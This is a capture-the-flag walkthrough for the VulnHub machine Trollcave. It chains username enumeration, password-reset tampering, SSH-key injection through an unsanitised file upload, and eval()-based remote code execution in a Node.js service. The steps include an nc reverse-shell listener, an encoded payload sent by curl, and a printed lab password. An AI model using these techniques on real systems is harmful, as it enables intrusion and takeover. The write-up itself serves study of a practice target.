# Trollcave Walkthrough (VulnHub)

## Initial Recon – Login Page Enumeration

While testing the login page, I noticed that the response messages change depending on the username. This made it possible to enumerate valid users.

### Discovered Usernames

- `dragon` → Over fire and over stone / Over water and over bone / Shining out like jewels of light / On a sheet of purest night  
- `cooldude89` → i am the dankest  
- `xer` → fave pronoun  
- `anybodyhome` → no one is  
- `onlyme` → It is what it is  
- `dave` → nah lol  
- `king` → Invalid username or password  
- `coderguy` → ;)  
- `Ian` → a  

This confirms a **username enumeration vulnerability**.

---

## Password Reset Vulnerability

While browsing further (and checking content related to `coderguy`), I found a password reset endpoint:

```
/password_rests/new
```

The reset functionality is flawed and allows manipulation of the `username` parameter.

- I reset the password for `xer` and logged in successfully  
- Resetting `dragon` directly was blocked, but parameter tampering still allowed targeting other users  

From the `dragon` account, I was able to retrieve credentials for the superadmin:

```
User: king  
Password: uFrrK3dXzWeZQ7JtGgZk4FT
```

---

## File Upload Exploitation → SSH Access

Inside the `king` account, there is an option to enable file uploads.

### Issue

The application does not sanitize file paths, allowing arbitrary file write.

### Step 1: Generate SSH Key

```bash
ssh-keygen -t rsa
```

Copy the public key and save it as:

```
key.txt
```

### Step 2: Inject SSH Key

Upload `key.txt` and place it in:

```
/home/rails/.ssh/authorized_keys
```

### Result

Now SSH into the machine as `rails`:

```bash
ssh rails@<target-ip>
```

---

## Local Enumeration (rails)

After logging in as `rails`, I found a file named:

```
calc.js
```

inside the `king` directory.

---

## Node.js Service Analysis (Port 8888)

The script runs a Node.js service on:

```
127.0.0.1:8888
```

Confirmed using:

```bash
netstat -tulnp
```

---

## Vulnerability – Unsafe eval()

The application exposes:

```
/calc?sum=
```

User input is passed directly into `eval()`.

### Test

```bash
curl "http://127.0.0.1:8888/calc?sum=1+1"
```

Output:

```
2
```

This confirms **Remote Code Execution (RCE)**.

---

## Exploitation – Reverse Shell

### Step 1: Prepare Payload

Use a Node.js reverse shell and modify IP + port.

Start a listener:

```bash
nc -lvnp <port>
```

---

### Step 2: Convert Payload to ASCII

```bash
python3 -c 'print(",".join(str(ord(c)) for c in open("troll.js").read()))'
```

---

### Step 3: Execute Payload

```bash
curl "http://127.0.0.1:8888/calc?sum=eval(String.fromCharCode(ASCII_PAYLOAD))"
```

This triggers the reverse shell.

---

## Privilege Escalation

The shell is received as:

```
king
```

This user already has root privileges.

### Get Flag

```bash
cat /root/flag.txt
```

---


## Final Thoughts

This machine is a good example of chaining multiple small issues:

- Poor input validation  
- Logic flaws in authentication  
- Dangerous use of `eval()`  

Together, they lead to full system compromise.
